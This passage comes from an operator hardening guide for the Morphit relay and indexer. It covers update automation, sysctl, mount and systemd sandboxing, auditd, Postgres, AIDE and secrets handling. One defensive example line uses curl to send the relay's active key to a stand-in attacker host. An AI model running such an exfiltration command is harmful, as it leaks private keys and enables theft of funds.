MORPHIT_AUTO_RESTART_TIME=04:30    # ... at this time of the server's clock
MORPHIT_DOCKER_UPDATES=on          # Docker's own updates, same major version
MORPHIT_NODE_UPDATES=on            # Node.js from NodeSource, same major (v1.24.8)
MORPHIT_TOR_UPDATES=on             # Tor from the Tor Project's repository (v1.24.8)
MORPHIT_AUTO_INSTALL_RELEASES=security   # security | all | off (§25b)
```

A file written by v1.24.7 gets the two v1.24.8 settings added at its
end on the next upgrade; your own lines stay as they are.

After a change, on this server: `sudo morphit-ops upgrade --heals`.

- **Ubuntu's security fixes** install every day through
  unattended-upgrades, from the security pockets only (no feature
  updates). Morphit names them by their real origin in
  `/etc/apt/apt.conf.d/52morphit-automatic-updates`
  (`origin=Ubuntu,archive=<codename>-security`). The usual
  `${distro_id}:…-security` names nothing on an Ubuntu-based system
  such as Linux Mint (there it reads `Linuxmint:zena-security`): a
  Mint server never installed a security fix that way.
- **The restart.** A kernel or libc fix needs one. When the day's
  automatic run finishes (`apt-daily-upgrade.timer`, early morning) and
  a restart is needed, it schedules one for `MORPHIT_AUTO_RESTART_TIME`
  by the server's clock (the next such time) — unless someone is logged
  in then, in which case a later day's run schedules it. It does so even
  after a run that installed nothing, so a restart already pending is
  done. Morphit's services are enabled at boot and its containers
  restart by themselves (`unless-stopped`).
- **Docker.** Docker Engine and containerd from Docker's own repository
  are not in Ubuntu's security pockets. Morphit adds that repository
  as apt reports it (origin, codename, label and its site,
  `download.docker.com`, so a source elsewhere calling itself Docker is
  never used) and pins each Docker package to its installed major
  version (`/etc/apt/preferences.d/morphit-docker-major`): Docker 29.x
  updates by itself, Docker 30 waits for a Morphit release tested with
  it. Installing one restarts Docker: BunkerWeb and the frontend are
  away for a few seconds.
- **Node.js (v1.24.8).** Node runs every Morphit service. A server
  installed online takes Node from NodeSource's repository
  (`deb.nodesource.com`): Morphit adds it to the automatic updates as
  apt reports it and pins Node to its installed major version
  (`/etc/apt/preferences.d/morphit-node-major`), so Node 22.x updates
  by itself and Node 24 waits for a tested Morphit release. A server
  installed from the offline bundle runs Node from `/usr/local`: each
  Morphit release names its Node (version and SHA-256), and the upgrade
  puts that Node in place — from the bundle, or downloaded from
  nodejs.org (directly, else through Tor; through Tor only on a
  zero-clearnet server) and kept only when its SHA-256 is the release's.
  A running program keeps the file it started from, so after apt
  replaces Node, `ops/scripts/morphit-node-restart.sh` (run by apt after
  every package change) restarts the Morphit services still running the
  old one, and writes each restart to the journal
  (`journalctl -t morphit-node-restart`).
- **Tor (v1.24.8).** Ubuntu's Tor falls months behind the Tor Project's
  security releases (on 2026-11-20 Ubuntu shipped 0.4.9.11 from June;
  the Tor Project, 0.4.9.17), and the Tor Project says not to use it.
  The upgrade moves Tor to the Tor Project's own repository: its site,
  or, where that is blocked, its onion
  (`apow7mjfryruh65chtdydfmqfpj5btws7nbocgtaovhvezgccyjazpqd.onion`)
  through this server's Tor. Its signing key must have the published
  fingerprint `A3C4F0F979CAA22CDBA8F512EE8CBC9E886DDD89` and its release
  file must be signed by it before anything is written. A copy of the
  installed Tor is downloaded first (`/var/lib/morphit/tor-rollback`);
  Tor is installed from the Tor Project with your `/etc/tor/torrc` kept,
  and must then connect, or the copy is reinstalled and the source
  removed. From then on its updates install by themselves (the package
  restarts Tor for a moment). Files: `/etc/apt/sources.list.d/morphit-torproject.sources`,
  `/usr/share/keyrings/deb.torproject.org-keyring.gpg` (kept current by
  the Tor Project's keyring package) and, for the onion on a clearnet
  server, `/etc/apt/apt.conf.d/52morphit-torproject-onion` (apt's proxy
  for that onion only).
- **Settings files you changed (v1.24.8).** unattended-upgrades skips
  any package whose update would ask about a settings file you changed
  and the package also changed. Morphit's file now keeps yours in that
  case (`--force-confdef --force-confold`; the package's new default is
  left beside it as `<file>.dpkg-dist`), so such a security fix still
  installs.
- **A zero-clearnet server** fetches all of this over Tor, as its apt
  already does.

Checked on each run: apt's own merged settings (`apt-config dump`),
an Ubuntu security source apt knows, Docker's and Node's candidates
staying on their major versions, the kept-settings options and the
restart script in apt's settings, and the `apt-daily` timers enabled
and active. Alerts
(the Matrix alert bot, §16):

| Event | When | Tier |
| --- | --- | --- |
| `apt:automatic_updates_stalled` | security fixes wait and no automatic run succeeded for 2 days | WARN |
| `apt:restart_pending` | a restart has been needed for 2 days (someone stays logged in, or the restart is off) | digest |
| `apt:security_updates_warn` / `_critical` | security fixes wait and automatic updates are off | WARN / CRITICAL |

To see it on the server:

```sh
apt-config dump | grep -E 'Origins-Pattern|Automatic-Reboot'
sudo unattended-upgrade -v --dry-run
sudo tail -n 30 /var/log/unattended-upgrades/unattended-upgrades.log
systemctl list-timers apt-daily.timer apt-daily-upgrade.timer
```

To turn it off: `MORPHIT_SECURITY_UPDATES=off` in
`/etc/morphit/updates.env`, then `sudo morphit-ops upgrade --heals`.
Morphit then removes its own files (including the Tor Project source;
Tor stays as installed), installs nothing and does not restart the
server; pending security fixes are reported as before.

### 37.3 Kernel sysctl hardening

Drop these into `/etc/sysctl.d/99-morphit-hardening.conf`:

```
# ─── Network: spoof / source-routing / redirect defenses ──
# Ignore source-routed packets (a 1990s LAN trick attackers
# still occasionally try).
net.ipv4.conf.all.accept_source_route = 0
net.ipv4.conf.default.accept_source_route = 0
net.ipv6.conf.all.accept_source_route = 0
net.ipv6.conf.default.accept_source_route = 0

# Ignore ICMP redirects (used in MITM / route-poisoning).
net.ipv4.conf.all.accept_redirects = 0
net.ipv4.conf.default.accept_redirects = 0
net.ipv4.conf.all.secure_redirects = 0
net.ipv6.conf.all.accept_redirects = 0
net.ipv6.conf.default.accept_redirects = 0

# Don't send ICMP redirects (we're not a router).
net.ipv4.conf.all.send_redirects = 0
net.ipv4.conf.default.send_redirects = 0

# Reverse-path filter.  Drop packets whose source IP wouldn't
# normally route back the way it came (anti-spoof).
net.ipv4.conf.all.rp_filter = 1
net.ipv4.conf.default.rp_filter = 1

# Log martian packets.  Spammy but useful during incident response.
net.ipv4.conf.all.log_martians = 1

# Ignore broadcast pings (smurf-attack defense).
net.ipv4.icmp_echo_ignore_broadcasts = 1

# Ignore bogus error responses.
net.ipv4.icmp_ignore_bogus_error_responses = 1

# SYN cookies — defends against SYN-flood DoS.
net.ipv4.tcp_syncookies = 1

# Increase the SYN backlog so a small SYN flood doesn't
# starve legitimate connections.
net.ipv4.tcp_max_syn_backlog = 4096

# ─── Kernel: information disclosure / privilege escalation ──
# Restrict /proc/kcore, /var/log/dmesg etc. to root.  Hides
# kernel pointers from local-unprivileged exploits.
kernel.dmesg_restrict = 1
kernel.kptr_restrict = 2

# Disable suid core dumps — they can leak secrets the suid
# binary handled.
fs.suid_dumpable = 0

# Restrict kernel logs.
kernel.printk = 3 4 1 3

# ptrace defense — prevent processes from attaching to OTHER
# processes' memory unless they're a parent or have CAP_SYS_PTRACE.
kernel.yama.ptrace_scope = 1

# Restrict perf_event so unprivileged users can't profile
# kernel addresses.
kernel.perf_event_paranoid = 3

# Disable BPF for non-root (Ubuntu default is 2 ≈ "root only").
kernel.unprivileged_bpf_disabled = 1
net.core.bpf_jit_harden = 2

# ─── Filesystem ──
# Only allow regular users to follow symlinks they own (or
# the directory's owner).  Hardlinks similarly.  Defends
# against /tmp-race attacks.
fs.protected_symlinks = 1
fs.protected_hardlinks = 1

# Protect FIFOs and regular files against world-writable-tmp
# overwrite races (5.x kernel feature).
fs.protected_fifos = 2
fs.protected_regular = 2
```

Apply without reboot:

```sh
sudo sysctl --system
# Read-back to confirm the file took effect:
sudo sysctl -a 2>/dev/null | grep -E 'kptr_restrict|tcp_syncookies|rp_filter' | sort -u
```

### 37.4 Filesystem mount hardening

Add these mount options to `/etc/fstab` to reduce what an
attacker can do if they get a writable foothold in /tmp,
/var/tmp, or /dev/shm:

```
# /etc/fstab — additions / modifications
tmpfs   /tmp        tmpfs   defaults,nosuid,nodev,noexec   0 0
tmpfs   /dev/shm    tmpfs   defaults,nosuid,nodev,noexec   0 0
# /var/tmp — bind-mount to /tmp so it shares the same hardening
/tmp    /var/tmp    none    bind                            0 0
```

`nosuid` defangs attempt to drop a setuid binary in /tmp and
exploit it.  `nodev` blocks creation of device nodes.  `noexec`
blocks running binaries from /tmp — most fileless droppers
download to /tmp and chmod+x.  ⚠ **Some installers and apt
hooks expect /tmp to be executable**; if `apt upgrade` starts
failing, temporarily remount /tmp without noexec for the
upgrade window:

```sh
sudo mount -o remount,exec /tmp
sudo apt upgrade
sudo mount -o remount /tmp  # back to fstab settings
```

Alternative: skip noexec on /tmp specifically and only apply
to /var/tmp + /dev/shm.  That's the conservative posture — most
of the attack value is in /dev/shm (which legitimate apps
rarely write to) and /var/tmp (used by long-lived caches), not
/tmp.

Apply:

```sh
sudo mount -a   # remount everything per fstab; failure here means a typo
sudo systemctl daemon-reload
# Verify:
mount | grep -E '/tmp|/dev/shm|/var/tmp'
```

### 37.5 Process / capability hardening for the Morphit services

Morphit ships systemd units in `ops/systemd/`.  As shipped they
run as **`User=root`**, matching the root-owned `/opt/morphit`
install tree and operator config (the canonical `morphit-ops` and
Ansible deployments both copy these units verbatim, so this is the
default everywhere).  Two hardening moves apply.  **First, and
highest-value: de-privilege them** — chown `/opt/morphit`'s config
+ data to a dedicated service user and set `User=`/`Group=` in
each unit (the unit's own header comment spells out exactly this).
**Second: add the systemd-level isolation below**, which tightens
the blast radius whether the service runs as root or as a
dedicated user.  Edit each service file (or create a drop-in at
`/etc/systemd/system/morphit-indexer.service.d/hardening.conf`,
similar for `morphit-relay.service`):

> **The web frontend has no systemd unit.**  The frontend is
> static HTML/CSS/JS built by `npm run build`; nginx serves it
> from `/var/www/morphit-frontend` (root path set in
> `ops/nginx/web.conf`).  Hardening for the web tier is an
> nginx-config concern, not a systemd one.

```ini
[Service]
# Filesystem isolation — paths here MUST match what the unit
# actually writes to (data dir, log dir).  Ubuntu's path
# conventions:
#
#   indexer:   /var/lib/morphit            (DB-adjacent state)
#   relay:     /var/lib/morphit-relay      (relay state, BLURT cache)
#   logs:      journald (every Morphit service logs there;
#              /var/log/morphit is root:morphit 0750 since
#              v1.21.1 and holds only root-written logs — the
#              upgrade's background checks, AIDE, rkhunter)
#
# NOTE: the canonical morphit-ops / Ansible install runs from
# /opt/morphit with DATA in Postgres (a Docker container reached
# over TCP) and logs in journald — so it writes almost nothing to
# the local filesystem. The /var/lib paths above are illustrative
# and apply only if you have deliberately relocated per-service
# state there; set ReadWritePaths to whatever YOUR install writes
# to (test with `ProtectSystem=strict`, then add paths for any
# "read-only file system" errors in the journal).
#
# Each service unit gets ONLY the paths it owns.  An indexer
# unit shouldn't list /var/lib/morphit-relay; a relay unit
# shouldn't list /var/lib/morphit.  This is part of the
# isolation goal — a compromised relay can't trample the
# indexer's data.
ProtectSystem=strict
ProtectHome=true
# Indexer service:
ReadWritePaths=/var/lib/morphit
# Relay service (use this line INSTEAD on the relay's drop-in):
# ReadWritePaths=/var/lib/morphit-relay
PrivateTmp=true
PrivateDevices=true
ProtectKernelTunables=true
ProtectKernelModules=true
ProtectKernelLogs=true
ProtectControlGroups=true
ProtectClock=true
ProtectHostname=true
ProtectProc=invisible
# Indexer: ProcSubset=all (with pid it cannot read the CPU and
# memory figures /v1/health reports). The relay can use pid.
ProcSubset=all

# Networking — IPv4/v6/UNIX, plus AF_NETLINK for the indexer
# (it reads the network interfaces; the shipped unit allows it).
# The relay's unit leaves AF_NETLINK out.
RestrictAddressFamilies=AF_UNIX AF_INET AF_INET6 AF_NETLINK
IPAddressDeny=any
# (then explicitly allow what we need; the strictest form
# requires you to allow each remote address individually,
# which is impractical for the indexer's chain RPC fanout.
# Pragmatic: allow everything but log it via auditd.  See §37.7.)
IPAddressAllow=any

# Privilege/capability isolation
NoNewPrivileges=true
CapabilityBoundingSet=
AmbientCapabilities=
RestrictSUIDSGID=true
RestrictNamespaces=true
LockPersonality=true
RestrictRealtime=true
# Node's V8 JIT needs writable-AND-executable memory pages, so
# MemoryDenyWriteExecute=true crashes the runtime at startup.
# Leave this off for Morphit's services.  If you ever ship a
# version that runs through `--jitless` (much slower), you can
# turn this on.
MemoryDenyWriteExecute=false
SystemCallArchitectures=native
# Node needs more syscalls than @system-service alone provides
# (epoll variants, getrandom, eventfd, sched_*, mmap with PROT_EXEC).
# @system-service + @network-io + the listed allowlist works for
# typical Node 22.x.  If your service still fails to start,
# inspect `journalctl -u <service> -n 100` for "blocked syscall"
# messages and add the syscall to the filter explicitly.
SystemCallFilter=@system-service @network-io
SystemCallFilter=~@privileged @resources @debug @mount @reboot @swap @raw-io @cpu-emulation @obsolete

# Resource limits (defense against fork bombs / memory leaks)
LimitNOFILE=16384
LimitNPROC=512
TasksMax=1024
```

Apply:

```sh
sudo systemctl daemon-reload
sudo systemctl restart morphit-indexer.service
sudo systemctl restart morphit-relay.service
# Confirm tightened settings took effect:
sudo systemctl show morphit-indexer.service | grep -E 'ProtectSystem|NoNewPrivileges|SystemCallFilter' | head
```

If the relay refuses to start after applying these (signed
broadcasts use Node native crypto which may need more
syscalls than the filter covers), relax incrementally:

1. Check `journalctl -u morphit-indexer.service -n 100` for
   `seccomp` denial entries.  They name the syscall that was
   blocked — `audit: type=1326 ... syscall=257 ...` — and you
   can add that syscall name to a permissive `SystemCallFilter`
   line.
2. Try `SystemCallFilter=@common` instead of `@system-service @network-io`.
   `@common` is broader and will catch more legitimate Node usage.
3. As a last resort, comment out the SystemCallFilter lines
   entirely and keep the other ProtectSystem / NoNewPrivileges /
   ReadWritePaths defenses — those alone still block 80% of
   the post-compromise attack surface.

The tradeoff matrix is: tighter config = harder to exploit if
the service is compromised, but more fragile to legitimate
runtime needs.  Accept the loosest setting that actually works.

### 37.6 auditd — log everything that looks suspicious

`auditd` is the kernel-level audit framework.  It's noisy by
default but indispensable when investigating "did anyone log
in via SSH between Tuesday and now."

```sh
sudo apt install -y auditd audispd-plugins
sudo systemctl enable --now auditd
```

Drop a Morphit-specific ruleset at `/etc/audit/rules.d/morphit.rules`:

```
# Watch successful + failed SSH logins
-w /var/log/auth.log -p wa -k auth-events

# Watch sudoers and PAM config — any change here is interesting
-w /etc/sudoers -p wa -k sudoers
-w /etc/sudoers.d -p wa -k sudoers
-w /etc/pam.d -p wa -k pam

# Watch the morphit user's authorized_keys — an attacker who
# wants persistence WILL drop a key here.
-w /home/morphit/.ssh/authorized_keys -p wa -k ssh-keys

# Watch crontabs — second favorite persistence mechanism.
-w /etc/cron.d -p wa -k cron
-w /etc/cron.daily -p wa -k cron
-w /etc/cron.hourly -p wa -k cron
-w /etc/crontab -p wa -k cron
-w /var/spool/cron -p wa -k cron

# Watch systemd unit dirs — third favorite.
-w /etc/systemd/system -p wa -k systemd
-w /lib/systemd/system -p wa -k systemd

# Watch Morphit's own files — config drift signals trouble.
-w /opt/morphit -p wa -k morphit-files

# Privileged escalation attempts
-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=4294967295 -k privesc

# Rule editing protection — make the ruleset itself immutable
# until reboot.  Comment out during testing.
# -e 2
```

Apply:

```sh
sudo augenrules --load
sudo systemctl restart auditd
# Read recent events:
sudo aureport -i --summary
sudo ausearch -k ssh-keys -ts today
```

Configure auditd's own log rotation in `/etc/audit/auditd.conf`:

```
max_log_file = 50          # MB
num_logs = 8
max_log_file_action = ROTATE
disk_full_action = SYSLOG  # don't halt the system if /var fills
disk_error_action = SYSLOG
```

### 37.7 AppArmor profiles for Morphit services

Ubuntu ships AppArmor enabled by default; verify:

```sh
sudo aa-status
# Should show "apparmor module is loaded" and a list of confined
# profiles.  If it's not loaded, you're on a stripped image
# (or AppArmor was disabled deliberately).
```

Custom profiles for `morphit-indexer` and `morphit-relay` are
**aspirational** (writing a tight AppArmor profile that doesn't
break Node + libsodium + every npm transitive is a research
project).  The pragmatic posture:

1. Confine `nginx` (already covered by Ubuntu's stock profile).
2. Confine `postgresql` (also stock).
3. Leave the Node services in `unconfined` mode — the systemd
   hardening in §37.5 covers the same isolation surface for
   those.

If you want to explore writing a Morphit-specific profile,
start with `aa-genprof` while running the relay in a non-prod
environment and exercise the full surface.  Expect 2-4 hours
of profile tuning before it's stable.

### 37.8 Postgres hardening beyond `listen_addresses`

§34 covers `listen_addresses = 'localhost'`.  Three more
defenses to apply:

**a. SCRAM-SHA-256 password hashing.**  Ubuntu 24's default is
already SCRAM-SHA-256; older versions used MD5.  Verify:

```sh
sudo -u postgres psql -t -c "SHOW password_encryption;"
# Expected: scram-sha-256
# DANGER:   md5
```

If MD5, switch:

```sh
sudo -u postgres psql -c "ALTER SYSTEM SET password_encryption = 'scram-sha-256';"
sudo systemctl reload postgresql
# Now CHANGE every password (just-flipping the setting doesn't
# rehash existing passwords; they stay MD5 until reset):
sudo -u postgres psql -c "ALTER USER morphit_indexer WITH PASSWORD '<new password>';"
```

**b. pg_hba.conf — peer auth for local, scram for everything else.**
Edit `/etc/postgresql/*/main/pg_hba.conf`:

```
# TYPE   DATABASE    USER       ADDRESS         METHOD
local    all         postgres                   peer
local    all         all                        peer
host     morphit_indexer  morphit_indexer  127.0.0.1/32  scram-sha-256
host     morphit_indexer  morphit_indexer  ::1/128       scram-sha-256
# DENY EVERYTHING ELSE (implicit; anything not matched above rejects)
```

`peer` for local sockets means Postgres trusts the OS-level UID
of the connecting process, no password needed — that's how the
backup script and DB shell login work.  `scram-sha-256` for the
TCP loopback is what Morphit's indexer + relay use, and the
password is in the `.env` file (which is `0640 root:morphit` per
§37.10).

Apply:

```sh
sudo systemctl reload postgresql
# Test that the morphit_indexer user from localhost still works:
psql -h 127.0.0.1 -U morphit_indexer -d morphit_indexer -c 'SELECT 1;'
# Test that postgres user via socket still works:
sudo -u postgres psql -c 'SELECT 1;'
```

**c. Database-level CONNECT permission.**  Drop ambient
CONNECT for the morphit_indexer role on databases it doesn't need:

```sh
sudo -u postgres psql <<'PSQL'
REVOKE ALL ON DATABASE postgres FROM morphit_indexer;
REVOKE ALL ON DATABASE template0 FROM morphit_indexer;
REVOKE ALL ON DATABASE template1 FROM morphit_indexer;
GRANT  CONNECT ON DATABASE morphit_indexer TO morphit_indexer;
PSQL
```

**d. Statement-level audit (optional).**  `pg_audit` is an
extension that logs every DDL + DML — useful for detecting
tampering, but adds 5-15% overhead.  Recommended for a high-
value canonical operator host, optional otherwise.  Install
with `apt install postgresql-17-pgaudit` (match the major
version installed) and configure via
`shared_preload_libraries = 'pgaudit'` in `postgresql.conf`
plus `pgaudit.log = 'write,ddl'` in the morphit DB's
configuration.  Restart Postgres to take effect.

**e. `statement_timeout` — defense-in-depth against runaway
queries.**  Morphit's pg pool
(`apps/indexer/src/db/pool.ts`) sets `connectionTimeoutMillis:
5000` and `idleTimeoutMillis: 30000`, but deliberately does
**not** set a pool-level `statement_timeout` — doing so at the
client would force a single value across both the indexer
worker (which writes blocks one-at-a-time and stays sub-second
in steady state) and ad-hoc psql sessions an operator might
use for maintenance.  The right place to set this defense is
at the Postgres server, per-database, where the operator
owns the value:

```sh
# Set a 30-second per-statement ceiling for the indexer DB.
sudo -u postgres psql -d morphit_indexer -c \
    "ALTER DATABASE morphit_indexer SET statement_timeout = '30s';"
```

This applies to all **new** connections from this point on.
Existing pool connections keep the old value until they
recycle, so reload the services to pick it up promptly:

```sh
sudo systemctl restart morphit-indexer morphit-relay
```

**Choice of value.**  `30s` is comfortable for Morphit's normal
HTTP API + per-block indexer transactions (steady-state
queries run in sub-second; 30s is two orders of magnitude of
headroom).  Bump to `60s` if you're running unusually large
backfills or your instance has accumulated tables beyond
typical scale.  `0` (unlimited) is Postgres's unsafe default —
don't leave it there.

**Initial backfill on a fresh instance.**  The poller drains
the chain block-by-block with one transaction per block.  No
single statement is ever a deep replay; each block's write
stays well under the timeout even when catching up from
genesis on a brand-new instance.  No special handling needed.

**Posting-key backfill.**  On every indexer boot, a
one-shot idempotent backfill populates the `accounts.posting_pubkey`
column (added in schema v36) — the durable BLT posting key shown on
the order cards' identity line and used by the chat PDF export. It
runs `ALTER TABLE accounts ADD COLUMN IF NOT EXISTS posting_pubkey`
(so the column lands on an already-running instance at the next
`morphit-ops upgrade` without a tracked migration), then fills any
`NULL` rows in creation-block order (batched, capped per boot) by
reading each account's current `posting.key_auths[0][0]` from the
chain. It is fire-and-forget and NEVER blocks startup or ingestion;
a failure only logs a warning. Nothing to configure. Expect one of:

- `posting_key_backfill_done` (INFO) — payload `{ensuredColumn,
  scanned, updated, remaining}`. `remaining > 0` just means the cap
  was hit this boot; the rest fill on subsequent boots. Once
  `updated` and `remaining` are both 0, every known account has its
  key and the line stops appearing.
- `posting_key_backfill_failed` (WARN) — a chain-read or DB hiccup;
  harmless, retried next boot. The order cards simply omit the key
  line for un-backfilled accounts until then.

**Ad-hoc long queries.**  If you ever need to run a one-off
long query (analytics from psql, a custom report), override
per-session without changing the database default:

```sql
SET statement_timeout = 0;
-- long query here
RESET statement_timeout;
```

**Verify it took effect:**

```sh
sudo -u postgres psql -d morphit_indexer -c \
    "SHOW statement_timeout;"
# Expected: 30s
```

You can also verify per-role from inside a Morphit-side psql
session by setting `MORPHIT_INDEXER_DATABASE_URL` and running
`psql "$MORPHIT_INDEXER_DATABASE_URL" -c 'SHOW
statement_timeout;'` — that proves the indexer user picks up
the database-level default through the connection string.

### 37.9 Filesystem integrity monitoring with AIDE

AIDE (Advanced Intrusion Detection Environment) baselines every
file's hash and reports changes.  Install once, run nightly,
review the diff in the morning:

```sh
sudo apt install -y aide
# Generate the initial baseline.  ⚠ Do this AFTER the system
# is fully configured — a baseline of a half-installed system
# won't tell you anything useful.
sudo aideinit
sudo cp /var/lib/aide/aide.db.new /var/lib/aide/aide.db
```

Configure to ignore noisy paths (logs, /var/cache, /tmp).  Edit
`/etc/aide/aide.conf` to taste — Ubuntu's default config is
reasonable but mentions the package's own paths heavily; trim
those before baselining.

Schedule nightly check:

```cron
# /etc/cron.d/aide-morphit
30 3 * * *  root  /usr/bin/aide --check 2>&1 | mail -s "AIDE on $(hostname)" your-pager@example.com
```

Three things to know:

1. AIDE will alert on every legitimate change too (apt
   upgrades, log rotation, `/var/lib/morphit` writes).  Tune
   the config to ignore those paths or accept the noise.
2. The AIDE database itself MUST be protected — an attacker
   who compromises root can update the baseline to hide their
   tracks.  Mitigations: store the baseline on read-only media
   (rare) or, more practically, rsync the baseline off-host
   nightly so an attacker can't quietly rewrite it.
3. AIDE does not replace antivirus.  It's a tripwire, not a
   scanner.

For a lighter-weight alternative, `debsums` checks the integrity
of installed Debian packages against the package manager's
manifests:

```sh
sudo apt install -y debsums
sudo debsums -c   # report changed package files
```

Less comprehensive than AIDE but zero-config.

### 37.10 Secrets file hygiene

The Morphit services read `MORPHIT_RELAY_ACTIVE_KEY_FILE`,
Postgres credentials, etc., from environment files (typically
`/etc/morphit/relay.env`, `/etc/morphit/indexer.env`).  These
files MUST be `0640`, owned `root:morphit` — root owns them, the
`morphit` service group reads them (what the canonical `morphit-ops` /
Ansible install lays down, and what §37.19 verifies):

```sh
sudo chown root:morphit /etc/morphit/indexer.env
sudo chmod 0640 /etc/morphit/indexer.env
sudo chown root:morphit /etc/morphit/relay.env
sudo chmod 0640 /etc/morphit/relay.env

# Verify:
ls -l /etc/morphit/*.env
# Expected: -rw-r----- 1 root morphit ... (octal 640)
```

The shipped systemd unit sources this file from its `ExecStart`
wrapper (`set -a; . /etc/morphit/indexer.env; set +a` — a shell
wrapper is used deliberately so both `KEY=value` and `export
KEY=value` forms load), which respects the 0640 perm. (If you
switch to an `EnvironmentFile=/etc/morphit/indexer.env` directive
instead, systemd reads it as root before dropping to the service
user — either way the 0640 file is only ever read by a privileged
reader.)

**Don't:**

- Store secrets in `/opt/morphit/.env` (world-readable in a
  default git checkout)
- Echo secrets to logs (Morphit's logger redacts context-object
  keys whose name matches a secret-suffix pattern — `*_KEY*`,
  `*_PASSWORD`, `*_PASSPHRASE`, `*_SECRET`, `*_TOKEN`, `*_WIF`,
  `*_MNEMONIC`, plus the camelCase variants `apiKey`,
  `activeKey`, `userPassword`, etc.  Public identifiers like
  `publicKey` / `VAPID_PUBLIC_KEY` are explicitly exempt.  See
  `isSecretContextKey` / `redactSecrets` in
  `apps/indexer/src/log/index.ts` for the canonical list and
  unit tests in `apps/indexer/test/log.test.ts` for coverage.
  If you add a new secret-shaped env var with a non-matching
  name, either rename it to fit the pattern or extend the
  allow-list)
- Commit `.env` files to your operator-config repo (use
  `.env.example` with placeholder values, .gitignore the real
  one)
- Pass secrets via command-line args (`/proc/<pid>/cmdline`
  is world-readable)

**Optional but recommended:** encrypted-at-rest secrets via
`age` or `sops`:

```sh
# Initial setup
sudo apt install -y age
age-keygen -o /root/.config/age/morphit-secrets.key
chmod 600 /root/.config/age/morphit-secrets.key

# Encrypt the env file
age -r "$(cat /root/.config/age/morphit-secrets.key | grep '#' | cut -d ' ' -f2)" \
    -o /etc/morphit/indexer.env.age \
    < /etc/morphit/indexer.env

# Wrap the systemd unit so it decrypts at boot:
ExecStartPre=/usr/bin/age -d -i /root/.config/age/morphit-secrets.key -o /run/morphit/indexer.env /etc/morphit/indexer.env.age
EnvironmentFile=/run/morphit/indexer.env
ExecStopPost=/bin/rm -f /run/morphit/indexer.env
```

This means the disk-image of a stolen drive doesn't reveal
secrets; only the running system can decrypt them.  An attacker
who has root on the live system can still read them, but disk
theft + offline forensics is defeated.

#### 37.10.1 The relay's active key — your single highest-value secret

Cross-references the **2026-05-07 deep audit of active/owner
key handling** (`SECURITY.md` §1b).  The audit was user-side
(browser code), but this subsection captures the operator-side
implications a sysadmin needs to verify.

The relay holds **one long-lived hot active key** on disk: the
WIF (or encrypted envelope) at `MORPHIT_RELAY_ACTIVE_KEY_FILE`.
Inside the running process it's a long-lived `string` field on
the config object — `relayActiveKeyWif` — used to sign every
account-create, every welcome-bonus transfer, every loyalty-
milestone BP power-up.  This key is the operator's single
highest-value secret on the system.  If an attacker reads it,
they can drain the operator's BLURT balance and reassign
delegated BP.

**What the user-side audit gives the operator:** nothing direct.
The user's keys never touch your server.  Compromised user
keys are user problems, not operator problems.

**What you (the operator) must verify:**

1. **`MORPHIT_RELAY_ACTIVE_KEY_FILE` permissions.**  Owned by
   root (so only root can replace it), group `morphit-relay`,
   mode `0640`: readable by the relay's service user through the
   group bit and by nobody else. The relay unit's root pre-start
   helper (`ops/scripts/morphit-service-perms.sh`) puts it back to
   exactly that before every start. Verify with:

   ```sh
   ls -l "$(grep '^MORPHIT_RELAY_ACTIVE_KEY_FILE' /etc/morphit/relay.env | cut -d= -f2)"
   # Expected: -rw-r----- 1 root morphit-relay ...
   ```

2. **Encrypted-on-disk active key (recommended).**  Per ADR-0010
   §4, the active key file may be a passphrase-encrypted
   envelope rather than a bare WIF.  See `§3` of this doc for
   the migration script (`apps/relay/scripts/encrypt-active-key.ts`).  The
   passphrase is not typed at boot: it is sealed next to the
   envelope as a systemd credential bound to this host's key
   (not a TPM), so the relay unlocks unattended. A copy of the
   whole disk therefore holds everything needed to unlock the
   key; only full-disk encryption (§37.11) protects a stolen
   disk image.

3. **Systemd hardening covers process memory.**  §37.5 is
   already in effect for `morphit-relay.service` if you
   followed §37 in order.  The relevant directives that
   protect process memory of the running relay are:

   - (`MemoryDenyWriteExecute` stays **off** — the relay runs on
     Node/V8 via `tsx`, whose JIT needs writable+executable pages,
     exactly as §37.5 explains; the shipped `morphit-relay.service`
     ships `MemoryDenyWriteExecute=no`)
   - `RestrictNamespaces=yes`, `LockPersonality=yes`,
     `NoNewPrivileges=yes`
   - `ProtectSystem=strict`, `ProtectHome=yes`,
     `PrivateTmp=yes`
   - `CapabilityBoundingSet=` (empty — no caps)
   - `SystemCallFilter=@system-service @network-io`

   These don't prevent in-process memory reads (you'd need a
   kernel-level seccomp filter for that — out of scope for a
   user-space service), but they prevent the relay's
   process from being escalated, ptrace'd by a non-root
   peer, or used as a pivot to attack other services.

4. **AppArmor profile (optional, manual).**  §37.7 describes
   the profile you could write for `morphit-relay`: deny all
   filesystem access except the key file, the env file and
   the IPC socket. Morphit does not ship one yet, and the
   playbook only prints advice for it. With such a profile,
   an attacker who finds an RCE in the relay's HTTP layer
   could not read other files on the host.

5. **No exfil channel.**  §37.13 (UFW egress allowlist)
   limits outbound connections to your Blurt RPC pool.
   Even with code execution inside the relay, an attacker
   can't `curl -d "$ACTIVE_WIF" attacker.example/`.

6. **Backup hygiene.**  §37.12 covers age-encrypted backups.
   **Do NOT include the bare WIF in any backup that isn't
   itself encrypted.**  If your `/etc/morphit/keys/` is in
   a snapshot, that snapshot needs to be encrypted with the
   same care.

7. **Owner key NEVER on the server.**  Per §0 (Initial
   account setup), the **owner key for `@morphit-relay`
   stays on paper, in a safe, off any networked machine**.
   Without the owner key offline, you cannot rotate the
   active key after a compromise.  Without rotation, a
   stolen active key is a stolen-forever active key.  This
   is the single most important sysadmin discipline for
   running a relay.

**What the audit tells you when something goes wrong:**

If a structured-log line `envelope_unlock_via_credential_file`
(or `envelope_unlock_via_env_plaintext`) is emitted at boot but
the relay subsequently fails to broadcast a transfer with an
"invalid signature" error, the in-memory active key may have
been corrupted by an attacker who has root.  Stop the relay
immediately (§7 — Suspected relay compromise) and rotate.

If you find unexplained `transfer` ops on `@morphit-relay`'s
chain history that you didn't initiate (welcome-bonus drainer
ops are normal; ops to unknown accounts are not), the active
key is presumed compromised.  §7 + §8 documents the response.

**What this subsection does NOT cover:**

- Browser-side user-key handling.  See `SECURITY.md` §1b for
  that audit.
- Multi-instance setups where `@morphit-relay` and
  `@morphit-relay-2` share an owner.
- Hardware-key-backed operator keys.  Out of scope today;
  Yubico's PKCS#11 path against secp256k1 isn't supported by
  any Blurt signing library, so the operator's active key
  is necessarily a software key.  This is a Blurt-protocol
  limitation, not a Morphit one.

### 37.11 Disk encryption (LUKS)

